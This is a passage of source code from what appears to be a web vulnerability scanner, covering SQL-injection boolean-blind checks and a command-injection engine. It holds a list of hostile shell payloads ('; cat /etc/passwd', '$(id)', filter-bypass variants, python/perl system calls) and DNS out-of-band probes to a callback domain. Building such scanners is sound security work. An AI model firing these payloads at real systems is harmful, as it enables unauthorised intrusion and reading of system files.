                            # Let the backend SQL error be swallowed ⇒ Response body length 0 ⇒ diff≈0.83 with baseline ⇒ this section.
                            # Now changed to: If the comparison response is 0/429/5xx/empty body ⇒ the comparison is invalid, and it may not be used to reject.
                            _benign = '1zq7benign'
                            try:
                                _bu = build_attack_url(url, param, _benign, parsed_query)
                                _br = await async_get(_bu, session=session, timeout=timeout, no_retry=True)
                                if isinstance(_br, tuple) and len(_br) >= 2:
                                    _b_status, _b_text = _br[0], (_br[1] or "")
                                    if _b_status in (0, 429) or _b_status >= 500 \
                                            or not _b_text.strip():
                                        self.log_debug(
                                            f"参数 {param} 良性对照响应无效（HTTP {_b_status}，"
                                            f"体长 {len(_b_text)}）⇒ 该对照不构成证据，"
                                            f"不据此否决 A/B 已通过的布尔差异"
                                        )
                                    else:
                                        _bhas, _bdiff = self.has_response_diff(
                                            normal_resp,
                                            (_b_status, self.strip_payload_reflection(_b_text, _benign), {}),
                                            threshold=0.15,
                                        )
                                        if _bhas and _bdiff >= 0.15:
                                            self.log_debug(
                                                f"参数 {param} 良性对照亦产生响应差异，"
                                                f"判定纯回显噪声，按 fail-closed 不报布尔盲注"
                                            )
                                            return None
                            except Exception:  # noqa: BLE001
                                logger.debug("suppressed exception (engine audit)")
                            try:
                                rresp = await async_get(attack_url, session=session, timeout=timeout, no_retry=True)
                            except Exception:  # noqa: BLE001
                                rresp = None
                            if isinstance(rresp, tuple) and len(rresp) >= 2:
                                r_status, r_text = rresp[0], rresp[1] or ""
                                if r_status in (0, 429) or r_status >= 500:
                                    self.log_debug(
                                        f"参数 {param} 重放响应不稳定 (HTTP {r_status})，按⑧跳过"
                                    )
                                    continue
                                r_has, r_diff = self.has_response_diff(
                                    normal_resp,
                                    (r_status, self.strip_payload_reflection(r_text, payload), {}),
                                    threshold=0.15
                                )
                                if not r_has or r_diff < 0.15:
                                    self.log_debug(
                                        f"参数 {param} A/B通过但重放差异消失 ({r_diff:.1%})，"
                                        f"判定为响应抖动，按⑧跳过"
                                    )
                                    continue
                            # The 'skeleton consistency' constraint is excluded, and reflective verification is no longer applicable here (otherwise, it will be filtered by WAF).
                            if ab_result.get('evidence') == 'A/B 仅数字令牌差异':
                                _confirmed = {
                                    'url': url,
                                    'parameter': param,
                                    'payload': payload,
                                    'type': 'SQL注入-布尔盲注(数字骨架A/B)',
                                    'severity': 'High',
                                    'engine_confidence': '高',
                                    'confidence': 'high',
                                    'evidence': 'A/B 数字骨架一致且数字令牌集不同（剥离 payload 反射后有差异），'
                                                '判定无特征布尔差异成立；'
                                                '[差分锚点] matched_param=' + param + '; diff_text=布尔差分：同一数字骨架下 A/B 响应数字令牌集不同（对照差分成立；链条证据=布尔差异链）',
                                    'matched_param': param,
                                    'diff_text': 'A/B 布尔差分：同一数字骨架下响应数字令牌集不同（剥离 payload 反射）',
                                    'diff_ratio': 0.3,
                                    'elapsed': elapsed,
                                    'db_type': db_type,
                                    'method': 'boolean_based',
                                    'ab_verified': True,
                                    'reflection_verified': False,
                                    'digit_skeleton_verified': True,
                                }
                                break
                            _rev_text = ''
                            if reverse_payload and _budget_left() >= _BUDGET_RESERVE_S:
                                try:
                                    _rvu = build_attack_url(url, param, reverse_payload, parsed_query)
                                    _rv = await async_get(_rvu, session=session, timeout=timeout, no_retry=True)
                                    if (isinstance(_rv, tuple) and len(_rv) >= 2
                                            and _rv[0] not in (0, 429) and _rv[0] < 500):
                                        _rev_text = _rv[1] or ''
                                except Exception:  # noqa: BLE001
                                    _rev_text = ''
                            if _rev_text:
                                _sig_ok, _sig_why, _a_d, _r_d = self._boolean_reverse_baseline_signature(
                                    normal_resp, attack_text, _rev_text, payload, reverse_payload
                                )
                                if _sig_ok:
                                    self.log_debug(
                                        f'参数 {param} 布尔语义签名成立：{_sig_why}'
                                    )
                                    _confirmed = {
                                        'url': url,
                                        'parameter': param,
                                        'payload': payload,
                                        'type': f'SQL注入-布尔盲注({desc})',
                                        'severity': 'High' if _a_d > 0.5 else 'Medium',
                                        'engine_confidence': '高' if _a_d > 0.5 else '中',
                                        'confidence': 'high' if _a_d > 0.5 else 'medium',
                                        'evidence': f'{_sig_why}（逆命题 {reverse_payload}）',
                                        'diff_ratio': _a_d,
                                        'reverse_diff_ratio': _r_d,
                                        'elapsed': elapsed,
                                        'db_type': db_type,
                                        'method': 'boolean_based',
                                        'ab_verified': True,
                                        'reverse_baseline_verified': True,
                                        'reflection_verified': False,
                                    }
                                    break
                                self.log_debug(
                                    f'参数 {param} 布尔语义签名不成立：{_sig_why}'
                                )
                            #    ReadNews.aspx: base 30614B / true 22936B / false 13528B，
                            try:
                                _pair_a_ok, _pair_a_diff = self.has_response_diff(
                                    normal_resp,
                                    (attack_status, self.strip_payload_reflection(attack_text or "", payload), {}),
                                    threshold=0.15,
                                )
                                _pair_r_ok, _pair_r_diff = self.has_response_diff(
                                    normal_resp,
                                    (200, self.strip_payload_reflection(_rev_text or "", reverse_payload), {}),
                                    threshold=0.15,
                                )
                                _pair_a_text = str(self.strip_payload_reflection(attack_text or "", payload))
                                _pair_r_text = str(self.strip_payload_reflection(_rev_text or "", reverse_payload))
                                _pair_max_len = max(len(_pair_a_text), len(_pair_r_text), 1)
                                _pair_gap = abs(len(_pair_a_text) - len(_pair_r_text)) / _pair_max_len
                                if (
                                    _pair_a_ok
                                    and _pair_r_ok
                                    and _pair_a_diff >= 0.30
                                    and _pair_r_diff >= 0.15
                                    and _pair_a_text != _pair_r_text
                                    and _pair_gap >= 0.30
                                ):
                                    self.log_debug(
                                        f"参数 {param} 双向单调差分成立: a_diff={_pair_a_diff:.1%}, "
                                        f"r_diff={_pair_r_diff:.1%}, pair_gap={_pair_gap:.1%}"
                                    )
                                    _confirmed = {
                                        "url": url,
                                        "parameter": param,
                                        "payload": payload,
                                        "type": "SQL注入-布尔盲注疑似(数值布尔真(OR,双向单调))",
                                        "severity": "Medium",
                                        "engine_confidence": "中",
                                        "confidence": "medium",
                                        "evidence": (
                                            f"双向单调差分: 真命题偏离 {_pair_a_diff:.1%}, "
                                            f"逆命题偏离 {_pair_r_diff:.1%}, "
                                            f"两命题互异且分叉 {_pair_gap:.1%} (≥30%)"
                                        ),
                                        "diff_ratio": max(_pair_a_diff, _pair_r_diff),
                                        "elapsed": elapsed,
                                        "db_type": db_type,
                                        "needs_manual": True,
                                    }
                                    break
                            except Exception:  # noqa: BLE001 - audit logging must never break the scan
                                logger.debug("suppressed exception (engine audit)")
                            if _budget_left() <= 0:
                                self.log_debug(
                                    f"预算耗尽（剩 {_budget_left():.1f}s），跳过反射验证并收口"
                                )
                                break
                            try:
                                # 2026-10-21: The reflective verifier internally fixes the timeout to 25s, uncontrollable ⇒ use wait_for.
                                reflected, reflect_evidence = await asyncio.wait_for(
                                    self.reflective_validator.validate_reflection(
                                        url, param, payload, parsed_query, session,
                                        baseline_resp=normal_resp
                                    ),
                                    timeout=max(1.0, _budget_left()),
                                )
                            except Exception:  # noqa: BLE001 # 2026-10-26: Illegal full-width bracket notation, ruff warning not effective (Inspection Report P1)
                                self.log_debug("反射验证未在预算内完成，按无反射处理")
                                reflected, reflect_evidence = False, ""
                            if reflected:
                                _confirmed = {
                                    'url': url,
                                    'parameter': param,
                                    'payload': payload,
                                    'type': f'SQL注入-布尔盲注({desc})',
                                    'severity': 'High' if diff_ratio > 0.3 else 'Medium',
                                    'engine_confidence': '高' if diff_ratio > 0.3 else '中',
                                    'confidence': 'high' if diff_ratio > 0.3 else 'medium',
                                    'evidence': f'响应差异 {diff_ratio:.1%}, A/B验证通过, {reflect_evidence}',
                                    'diff_ratio': diff_ratio,
                                    'elapsed': elapsed,
                                    'db_type': db_type,
                                    'method': 'boolean_based',
                                    'ab_verified': True,
                                    'reflection_verified': True
                                }
                                break
                            self.log_debug(
                                f"参数 {param} A/B 差异稳定但无 token 反射，"
                                f"疑似 SPA/参数化噪声，布尔盲注降级为疑似"
                            )
                            _confirmed = {
                                'url': url,
                                'parameter': param,
                                'payload': payload,
                                'type': f'SQL注入-布尔盲注疑似({desc})',
                                'severity': 'Medium',
                                'engine_confidence': '中',
                                'confidence': 'low',
                                'evidence': f'响应差异 {diff_ratio:.1%}, A/B验证通过但无唯一token反射',
                                'diff_ratio': diff_ratio,
                                'elapsed': elapsed,
                                'db_type': db_type,
                                'method': 'boolean_based_suspect',
                                'ab_verified': True,
                                'reflection_verified': False
                            }
                            break
                    elif diff_ratio > 0.3:
                        benign_probe = '1zq7benign'
                        benign_url = build_attack_url(url, param, benign_probe, parsed_query)
                        benign_diff = 0.0
                        try:
                            bresp = await async_get(
                                benign_url, session=session,
                                timeout=_converge_timeout(settings.timeout, _budget_left()),
                                no_retry=True
                            )
                            # Otherwise, 'non-numeric input into numeric parameters ⇒ backend error swallowed ⇒ empty response' would
                            if isinstance(bresp, tuple) and len(bresp) >= 2 \
                                    and bresp[0] not in (0, 429) and bresp[0] < 500 \
                                    and (bresp[1] or "").strip():
                                _, benign_diff = self.has_response_diff(
                                    normal_resp,
                                    (bresp[0], self.strip_payload_reflection(bresp[1] or "", benign_probe), {}),
                                    threshold=0.15
                                )
                        except Exception:  # noqa: BLE001
                            benign_diff = 0.0
                        if benign_diff >= diff_ratio * 0.6:
                            self.log_debug(
                                f"参数 {param} 对良性值也有 {benign_diff:.1%} 差异，"
                                f"判定为参数化噪声，跳过疑似布尔盲注"
                            )
                            continue
                        try:
                            rresp = await async_get(attack_url, session=session, timeout=timeout, no_retry=True)
                        except Exception:  # noqa: BLE001
                            rresp = None
                        if isinstance(rresp, tuple) and len(rresp) >= 2:
                            r_has, r_diff = self.has_response_diff(
                                normal_resp,
                                (rresp[0], self.strip_payload_reflection(rresp[1] or "", payload), {}),
                                threshold=0.15
                            )
                            if not r_has or r_diff < 0.15:
                                self.log_debug(
                                    f"参数 {param} 重放后差异消失 ({r_diff:.1%})，"
                                    f"判定为响应抖动，跳过疑似布尔盲注"
                                )
                                continue
                        # Confirmed real injection (OR normal/AND empty or timeout/UNION echo/error/reflected token, choose two)
                        self.log_debug(
                            f"参数 {param} 响应差异 {diff_ratio:.1%} 但未过三层漏斗第二层"
                            f"（无A/B逆命题+稳定性复核），按⑧策略跳过疑似布尔盲注"
                        )
                        continue

                if 'UNION' in payload.upper() and attack_status == 200:
                    _db_kws = ['mysql', 'mariadb', 'postgresql', 'oracle', 'sqlite', 'mssql']
                    _attack_lower = attack_text.lower()
                    _normal_lower = (_normal_text or '').lower()
                    _payload_lower = payload.lower()
                    _db_hit = any(
                        kw in _attack_lower
                        and kw not in _normal_lower
                        and kw not in _payload_lower
                        for kw in _db_kws
                    )
                    if _db_hit:
                        _confirmed = {
                            'url': url,
                            'parameter': param,
                            'payload': payload,
                            'type': f'SQL注入-联合查询({desc})',
                            'severity': 'High',
                            'engine_confidence': '高',
                            'confidence': 'high',
                            'evidence': f'响应中包含数据库信息: {attack_text[:200]}',
                            'diff_ratio': 0.5,
                            'elapsed': elapsed,
                            'db_type': db_type,
                            'method': 'union_based'
                        }
                        break
            # See docs/records/incidents/2026-09-30-async-get-timeout-status-zero.md —— The original `except asyncio.TimeoutError` is always unreachable (async_get timeout is **return value** status=0); its semantics have been moved up to the `is_timeout_result` judgment at the beginning of this loop.
            except Exception as e:  # noqa: BLE001
                self.log_debug(f"检测异常: {e}")
        if _confirmed is None and _quote_500_evidence is not None:
            return _quote_500_evidence
        return _confirmed


# ============================================================
# CMDIEngine
# ============================================================
class CMDIEngine(BaseEngine):
    """命令注入检测引擎

    能力边界声明（2026-09-15 评审补录）
    - can_detect: 向命令类参数（cmd/exec/run/command/ping 等）注入分隔符/管道/反引号/命令替换 payload，基于回显特征、命令输出与 sleep/ping 时间基盲注判定；支持 interactsh 外带确认。
    - cannot_detect: 命令无回显且无外带通道时仅时间基盲注可判定、其它 payload 失效；WAF 转义或过滤元字符；输出被统一过滤抹平回显差异时可靠性下降。
    - 前置条件: 输入可到达系统命令拼接层（参数可注入点）；需要回显或时间延迟可观测／OOB 通道可用。
    """
    name = "cmdi"
    description = "命令注入检测引擎"
    # —— 模式C（2026-11-23 有限接线 header-command-injection，只背书不替代）——
    NUCLEI_TEMPLATE_IDS = ("header-command-injection",)
    NUCLEI_REQUIRED_SLICES = ("severity:critical,high",)
    _TOOL_BACKING_TYPE_PREFIX = "命令注入-CMD执行"
    _TOOL_BACKING_SINK_TOKENS = ("uid=", "gid=", "root:x:0:0:")
    _TOOL_BACKING_SCOPE = "cross-vector-same-sink"

    priority_params = [
        "cmd", "exec", "command", "run", "ping", "traceroute",
        "dig", "nslookup", "host", "shell", "bash", "sh",
        "system", "passthru", "popen", "proc_open",
        "exec", "system", "shell_exec", "passthru"
    ]

    payloads = [
        # R16q(2026-12-16): 强特征回显族置顶 —— 90s 引擎窗口 @2QPS 只够发 ~19 请求，
        # 强特征探针(cat /etc/passwd→root:x:0:0、id→uid=、echo→回显差分)判据必命中，
        # 必须优先消耗预算；慢探针(ps/netstat/uname)排后。实证见 memory R16p。
        (";id", "分号注入-id"),
        ("|id", "管道注入-id"),
        ("`id`", "反引号注入-id"),
        ("$(id)", "命令替换-id"),
        (";cat /etc/passwd", "cat passwd"),
        ("|cat /etc/passwd", "cat passwd管道"),
        (";echo test", "echo测试"),
        ("|echo test", "echo管道"),
        (";whoami", "whoami"),
        ("|whoami", "whoami管道"),
        (";uname -a", "系统信息"),
        ("|uname -a", "系统信息管道"),
        (";pwd", "当前目录"),
        ("|pwd", "当前目录管道"),
        (";ls -la", "ls命令"),
        ("|ls -la", "ls管道"),
        (";ps aux", "ps命令"),
        ("|ps aux", "ps管道"),
        (";netstat -an", "netstat命令"),
        ("|netstat -an", "netstat管道"),
        (";ifconfig", "ifconfig命令"),
        ("|ifconfig", "ifconfig管道"),
        (";id;", "多分号"),
        ("|id|", "多管道"),
        (";id|", "混合分隔"),
        ("|id;", "混合分隔反向"),
        (";id&&ls", "逻辑与"),
        (";id||ls", "逻辑或"),
        ("&id&ls", "Windows与"),
        ("&&id&&ls", "Windows双与"),
        (";${IFS}id", "IFS变量"),
        (";cat${IFS}/etc/passwd", "IFS+cat"),
        (";cat</etc/passwd", "重定向绕过"),
        (";cat$IFS/etc/passwd", "无空格"),
        (";%69%64", "URL编码"),
        (";$(echo%20id)", "echo+编码"),
        (";`echo%20id`", "反引号+编码"),
        (";id%0a", "换行绕过"),
        (";id%0d", "回车绕过"),
        (";id%09", "Tab绕过"),
        (";a=id;$a", "变量赋值"),
        (";eval id", "eval执行"),
        (";sh -c id", "sh执行"),
        (";bash -c id", "bash执行"),
        (";python -c 'import os;os.system(\"id\")'", "python执行"),
        (";perl -e 'system(\"id\")'", "perl执行"),
        ("&whoami", "Windows&"),
        ("&&whoami", "Windows&&"),
        ("|whoami", "Windows管道"),
        ("||whoami", "Windows或"),
        (";whoami", "Windows分号"),
        ("&ipconfig", "Windows ipconfig"),
        ("&systeminfo", "Windows systeminfo"),
        ("&ver", "Windows ver"),
        (";sleep 5", "sleep测试"),
        ("|sleep 5", "sleep管道"),
        (";ping -c 5 127.0.0.1", "ping测试"),
        ("|ping -c 5 127.0.0.1", "ping管道"),
        (";timeout /t 5", "Windows timeout"),
        ("&timeout /t 5", "Windows timeout&"),
        (";nslookup {{interactsh-domain}}", "DNS外带-nslookup"),
        ("|nslookup {{interactsh-domain}}", "DNS外带-管道"),
        (";dig {{interactsh-domain}}", "DNS外带-dig"),
    ]

    # Note: Only retain 'strong features' —— command outputs that are almost impossible to appear on a normal web page.
    CMD_OUTPUT_INDICATORS = [
        'uid=', 'gid=', 'groups=',
        'root:x:0:0:', 'nobody:x:', 'daemon:x:',
        'Linux version', 'GNU/Linux',
        'Ubuntu ', 'Debian ', 'CentOS ', 'Red Hat',
        'eth0', 'inet addr',
        'Mem:', 'Swap:',
        'LISTEN', 'ESTABLISHED',
        'Filesystem', 'Mounted on',
        'www-data',
        'Volume Serial Number', 'Directory of',
        'Active code page',
        'Host Name', 'OS Name', 'OS Version',
        'System Type', 'Processor(s)',
        'Total Physical Memory',
        'Available Physical Memory',
        'command not found', 'is not recognized',
        'permission denied',
        'cannot execute', 'failed to execute',
    ]

    def _detect_post_form(self, text: str) -> Optional[Tuple[str, Dict[str, str]]]:
        """A线(2026-12-16): 探测 POST 表单注入位（自包含实现，CMDIEngine）。仅当页面含显式
        method="post" 的 <form> 时返回 (action, fields)；无 method(HTML 默认 GET)或显式 get
        均回退原 GET query 通道，避免双发。input 提取跳过 password/submit 字段，hidden 保真。"""
        if not text or "<form" not in text.lower():
            return None
        m_method = re.search(r'<form[^>]*method=["\']?(\w+)', text, re.I)
        if not m_method or m_method.group(1).lower() != "post":
            return None
        m_act = re.search(r'<form[^>]*action=["\']?([^"\' >]+)', text, re.I)
        action = m_act.group(1) if m_act else ""
        fields: Dict[str, str] = {}
        for im in re.finditer(r'<input[^>]*>', text, re.I):
            tag = im.group(0)
            nm = re.search(r'name=["\']?([^"\' >]+)', tag, re.I)
            if not nm:
                continue
            low = tag.lower()
            if 'type="password"' in low or "type='password'" in low or 'type="submit"' in low:
                continue
            name = nm.group(1)
            if 'type="hidden"' in low:
                hv = re.search(r'value=["\']?([^"\']*)', tag, re.I)
                fields[name] = hv.group(1) if hv else ""
            else:
                fields.setdefault(name, "probeuser")
        if not fields:
            return None
        return action, fields

    async def check(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session,
        **kwargs
    ) -> Optional[Dict]:
        # 2026-10-21: Unify budget criteria (see header comments) —— entry budget gate + timeout convergence per request.
        _deadline = _resolve_deadline(kwargs)

        def _budget_left() -> float:
            """剩余预算（秒）。<=0 表示已无预算，调用方必须立即收口。"""
            return _budget_remaining(_deadline)

        if _budget_left() <= 0:
            self.log_debug(f"预算已耗尽（{param}），直接跳过 CMDI 检测")
            return None

        if normal_resp is None or not isinstance(normal_resp, tuple) or len(normal_resp) < 2:
            try:
                resp = await async_get(
                    url, session=session,
                    timeout=_converge_timeout(5, _budget_left()),
                    no_retry=True,
                )
                if isinstance(resp, tuple) and len(resp) >= 2:
                    normal_resp = (resp[0], resp[1] if resp[1] else "", resp[2] if len(resp) > 2 else {})
                else:
                    return None
            except Exception:  # noqa: BLE001
                return None

        if isinstance(normal_resp, tuple):
            _normal_status, _normal_text = normal_resp[0], normal_resp[1]
        else:
            _normal_status, _normal_text = normal_resp.status, await normal_resp.text()

        # A线(2026-12-16): POST 表单注入位探测——CMDI 主循环 payload 历史只走 GET query，
        # 表单 POST 参数位(natas9/10 needle)探不到。显式 method="post" 才进 POST 通道。
        _post_form = self._detect_post_form(_normal_text)
        _post_url = urljoin(url, _post_form[0]) if _post_form and _post_form[0] else (url if _post_form else None)
        _post_fields = dict(_post_form[1]) if _post_form else None
        if _post_form:
            self.log_debug(f"[CMDI] 检测到 POST 表单注入位 action={_post_form[0] or '(self)'} fields={list(_post_fields.keys())}")
        compliant = kwargs.get('compliant', False)
        is_static = kwargs.get('is_static', False)
        interactsh_domain = kwargs.get('interactsh_domain', None)
        timeout = settings.timeout

        if _budget_left() >= _BUDGET_RESERVE_S:
            if not await self._is_cmd_param(url, param, parsed_query, session):
                self.log_debug(f"参数 {param} 不像命令参数，跳过 CMDI 检测")
                return None

        payloads = self.reorder_payloads_by_param(param)

        if interactsh_domain:
            processed_payloads = []
            for payload, desc in payloads:
                if '{{interactsh-domain}}' in payload:
                    new_payload = payload.replace('{{interactsh-domain}}', interactsh_domain)
                    processed_payloads.append((new_payload, f"{desc}(外带)"))
                else:
                    processed_payloads.append((payload, desc))
            payloads = processed_payloads

        if is_static:
            payloads = payloads[:8]

        _req_budget = int(self.max_payloads) if self.max_payloads else len(payloads)
        # 通配符探针（base+wc）与带内主循环、带外回环共享同一份请求预算：
        # 先按最小 2 个请求预留通配符探针额度（预算不足则缩到剩余可用），
        # 再预留带外回环，最后把带内主循环砍到余量。
        _wc_budget = max(0, min(_WC_RESERVE_SLOTS, _req_budget - _BUDGET_MIN_INBAND))
        _oob_slots = 0
        if _req_budget - _wc_budget > _BUDGET_MIN_INBAND:
            _oob_slots = min(_OOB_RESERVE_SLOTS, _req_budget - _wc_budget - _BUDGET_MIN_INBAND)
        _inband_n = max(_BUDGET_MIN_INBAND, _req_budget - _oob_slots - _wc_budget)
        payloads = payloads[:_inband_n]
        self.log_debug(
            f"CMDI {param} 请求预算={_req_budget} 带内={len(payloads)} 通配符预留={_wc_budget} 带外预留={_oob_slots}"
        )

        _confirmed: Optional[Dict] = None

        # 族4修复2：带内判据打不中的 grep 通配符盲注形态（natas16），主循环前先试差分探针
        try:
            _wc_finding = None
            if _wc_budget > 0:
                _wc_finding = await self._probe_wildcard_grep(
                    url, param, parsed_query, session, _deadline,
                    max_requests=_wc_budget,
                )
        except Exception as _wc_ex:
            self.log_debug("通配符探针异常(忽略): " + type(_wc_ex).__name__)
            _wc_finding = None
        if _wc_finding:
            self.log_info("[CMDI] 通配符盲注差分命中 param=" + str(param))
            # 2026-12-03 族4B修复: 返回单个 dict（与主路径 return finding 一致）——
            # 外层 executor 对返回值做 _res.setdefault(...)，list 会 AttributeError
            return _wc_finding

        _waf_tracker = WafBlockTracker(family_bail=_WAF_BLOCK_BAIL)
        _payload_families = [classify_payload_family(_p) for _p, _ in payloads]

        for _idx, (payload, desc) in enumerate(payloads):
            _fam = _payload_families[_idx]
            if _waf_tracker.exhausted(_fam):
                continue
            if _budget_left() <= 0:
                self.log_debug(f"主 payload 循环预算耗尽（{param}），提前收口并返回已确认结果")
                break
            if compliant:
                await asyncio.sleep(0.3)

            is_time_based = any(kw in payload.lower() for kw in ['sleep', 'ping -c', 'timeout /t'])
            # 2026-10-21: Timeout convergence based on remaining budget (core fix).
            _base_timeout = 20 if is_time_based else timeout
            req_timeout = _converge_timeout(_base_timeout, _budget_left())
            # Timeout being **budget-truncated** is not evidence of 'target being hung by sleep' ⇒ Do not use it to judge time blind injection.
            # Semantics still apply if truncation is not severe (≥ half of base) ⇒ Retain original judgment.
            _timeout_truncated = req_timeout < (_base_timeout / 2.0)

            # A线(2026-12-16): 双通道发送——POST 表单位 async_post 注入 body，其余走原 GET。
            if _post_form and _post_url and _post_fields is not None:
                attack_url = _post_url
                _post_data = dict(_post_fields)
                _post_data[param] = payload
            else:
                attack_url = build_attack_url(url, param, payload, parsed_query)
                _post_data = None

            try:
                start_time = time.time()
                # ~11s (measured 0.2s timeout ×4 + backoff ≈ 10.9s), 2 payloads take 22s+,
                if _post_data is not None:
                    attack_resp = await async_post(attack_url, data=_post_data, session=session, timeout=req_timeout, no_retry=True)
                else:
                    attack_resp = await async_get(attack_url, session=session, timeout=req_timeout, no_retry=True)
                elapsed = time.time() - start_time

                if isinstance(attack_resp, tuple):
                    attack_status, attack_text = attack_resp[0], attack_resp[1]
                else:
                    attack_status, attack_text = attack_resp.status, await attack_resp.text()

                # See docs/records/incidents/2026-09-30-async-get-timeout-status-zero.md —— The original `except asyncio.TimeoutError` is always unreachable (async_get timeout is **return status=0** rather than throwing an exception); 'status code 0 means skip' discards the strongest signal of time blind injection (request being hung by SLEEP) as 'response instability' ⇒ Silent leak of time blind injection class **command injection** when the target hangs. Therefore, explicit judgment must be made before skipping.
                if is_timeout_result(attack_resp):
                    # Packets dropped silently by firewall, any `;sleep 5` payload will timeout ⇒ 100% false positive.
                    # Now: Timeout is just a **clue**, must go through the same A/B verification (delayed payload twice slow +
                    if is_time_based and not _timeout_truncated:
                        _v_ok, _v_slow, _v_fast = await self._verify_time_based_cmdi(
                            payload, url, param, parsed_query, session, compliant,
                            deadline=_deadline,
                        )
                        if _v_ok:
                            _confirmed = {
                                'url': url,
                                'parameter': param,
                                'payload': payload,
                                'type': f'命令注入-时间盲注({desc})',
                                'severity': 'High',
                                'engine_confidence': '高',
                                'confidence': 'high',
                                'evidence': (
                                    f"请求超时后 A/B 复核通过：延时 payload 两次平均 "
                                    f"{sum(_v_slow)/2:.1f}s，sleep 0 对照 {_v_fast:.1f}s"
                                ),
                                'time_based': True,
                                'timeout': True,
                                'time_verified': True,
                            }
                            break
                        self.log_debug(
                            f"请求超时但 A/B 复核未通过（延时 {_v_slow} / 对照 {_v_fast:.1f}s），"
                            f"按网络慢处理，不判时间盲注")
                        continue
                    if is_time_based and _timeout_truncated:
                        self.log_debug(
                            f"请求超时但超时被预算截断（{req_timeout}s < {_base_timeout}s），"
                            f"按预算截断处理，不判时间盲注"
                        )
                    self.log_debug(f"请求超时: {url}")

                # Accuracy fix: Server error/throttling/connection failure is unrelated to payload, skip
                if attack_status in (0, 429) or attack_status >= 500:
                    self.log_debug(f"攻击响应不稳定 (状态码 {attack_status})，跳过 payload: {payload[:30]}")
                    continue

                if not is_server_output(attack_status, attack_text):
                    self.log_debug(f"非服务端响应 (status={attack_status})，跳过 payload: {payload[:30]}")
                    continue

                if attack_status in (403, 406) and len(attack_text) < 100:
                    self.log_debug(f"检测到 WAF 阻断 (状态码 {attack_status})，尝试绕过...")
                    bypass_result = await self.try_waf_bypass(
                        url, param, payload, parsed_query, session,
                        "unknown", normal_resp
                    )
                    if bypass_result:
                        _confirmed = bypass_result
                        break
                    _action = _waf_tracker.note_block(_fam, _payload_families[_idx + 1:])
                    if _action == 'skip_family':
                        self.log_debug(f"WAF 阻断族 {_fam} 已达阈值，仅放弃该族后续 payload")
                    if _action == 'abandon_param' and not _waf_tracker.protected_pending(_payload_families[_idx + 1:]):
                        self.log_debug("WAF 按族持续阻断且绕过未成功，停止该参数后续检测")
                        break
                    continue

                # R16r(2026-12-16): 命令输出回显判据前置于 WAF 启发式。
                # 实证(见 memory R16p/R16r): natas9 的 ;cat /etc/passwd 回显 465KB 字典正文，
                # 其中含 "Azure"/"F5"/"CloudFront" 等英文词 ⇒ 正文侧 WAF 签名假阳性为 azure_waf，
                # 走 try_waf_bypass 分支 continue 后丢掉已到手的 root:x:0:0 强证据 ⇒ 引擎 MISS。
                # 处置: 先判命令输出（强证据，带基线对比+回显排除两层防误报），命中即收口；
                # 未命中再走 WAF 启发式（弱证据）分支。
                if self._has_cmd_output(attack_text, _normal_text or "", payload):
                    evidence = self._extract_cmd_output(attack_text)
                    _confirmed = {
                        'url': url,
                        'parameter': param,
                        'payload': payload,
                        'type': f'命令注入-CMD执行({desc})',
                        'severity': 'High',
                        'engine_confidence': '高',
                        'confidence': 'high',
                        'evidence': f"检测到命令输出: {evidence}",
                        'elapsed': elapsed,
                        'cmd_exec': True
                    }
                    break

                waf_type = await self.detect_waf(attack_text)
                if waf_type:
                    self.log_debug(f"检测到 WAF ({waf_type})，尝试绕过...")
                    bypass_result = await self.try_waf_bypass(
                        url, param, payload, parsed_query, session,
                        waf_type, normal_resp
                    )
                    if bypass_result:
                        _confirmed = bypass_result
                        break
                    _action = _waf_tracker.note_block(_fam, _payload_families[_idx + 1:])
                    if _action == 'skip_family':
                        self.log_debug(f"WAF 阻断族 {_fam} 已达阈值，仅放弃该族后续 payload")
                    if _action == 'abandon_param' and not _waf_tracker.protected_pending(_payload_families[_idx + 1:]):
                        self.log_debug("WAF 按族持续阻断且绕过未成功，停止该参数后续检测")
                        break
                    continue

                if is_time_based and elapsed > 4.0:
                    verified, slow_times, fast = await self._verify_time_based_cmdi(
                        payload, url, param, parsed_query, session, compliant,
                        deadline=_deadline,
                    )
                    if verified:
                        _confirmed = {
                            'url': url,
                            'parameter': param,
                            'payload': payload,
                            'type': f'命令注入-时间盲注({desc})',
                            'severity': 'High',
                            'engine_confidence': '高',
                            'confidence': 'high',
                            'evidence': (
                                f"延时 payload 两次平均 {sum(slow_times)/2:.1f}s，"
                                f"sleep 0 对照 {fast:.1f}s，差异显著（A/B 复核通过）"
                            ),
                            'elapsed': elapsed,
                            'time_based': True,
                            'time_verified': True
                        }
                        break
                    _confirmed = {
                        'url': url,
                        'parameter': param,
                        'payload': payload,
                        'type': f'命令注入-时间盲注疑似({desc})',
                        'severity': 'Medium',
                        'engine_confidence': '中',
                        'confidence': 'medium',
                        'evidence': (
                            f"单次延迟 {elapsed:.1f}s 但 A/B 复核未通过"
                            f"（延时 {slow_times} / 对照 {fast:.1f}s），可能为网络抖动"
                        ),
                        'elapsed': elapsed,
                        'time_based': True
                    }
                    break

                has_diff, diff_ratio = self.has_response_diff(
                    normal_resp,
                    (attack_status, self.strip_payload_reflection(attack_text, payload), {}),
                    threshold=0.2
                )
                #
                # Now: Only echo that appears when only the command is truly executed can be judged as 'suspicious':
                #   `uid=…gid=…`（id）、`drwx`/`-rw-`（ls）、`Directory of`（dir）、
                _cmd_ev = self._cmd_exec_evidence(attack_text, payload)
                if has_diff and _cmd_ev:
                    _confirmed = {
                        'url': url,
                        'parameter': param,
                        'payload': payload,
                        'type': f'命令注入-疑似({desc})',
                        'engine_confidence': '中',
                        'confidence': 'medium',
                        'evidence': (f"响应长度异常变化 {diff_ratio:.1%}；"
                                     f"且命中命令执行回显: {_cmd_ev}"),
                        'diff_ratio': diff_ratio,
                        'cmd_exec_evidence': _cmd_ev,
                    }
                    break
                if has_diff:
                    self.log_debug(
                        f"参数 {param} 长度变化 {diff_ratio:.1%} 但无命令执行回显 "
                        f"⇒ 不判命令注入")
                    continue

            # See docs/records/incidents/2026-09-30-async-get-timeout-status-zero.md —— The original `except asyncio.TimeoutError` is always unreachable (async_get timeout is **return value** status=0); its semantics have been moved up to the `is_timeout_result` judgment at the beginning of this loop.
            except Exception as e:  # noqa: BLE001
                self.log_debug(f"CMDI 检测异常 {param}: {e}")

        if _confirmed is not None:
            return self._apply_tool_backing_cmdi(_confirmed, target=url)

        # Note: _budget_left is a closure defined in this round, must call to get the value (passing the function object directly will
        if _oob_slots > 0:
            _oob = await self._try_oob_blind_confirm(
                url, param, parsed_query, session, _budget_left(), _oob_slots)
        else:
            _oob = None
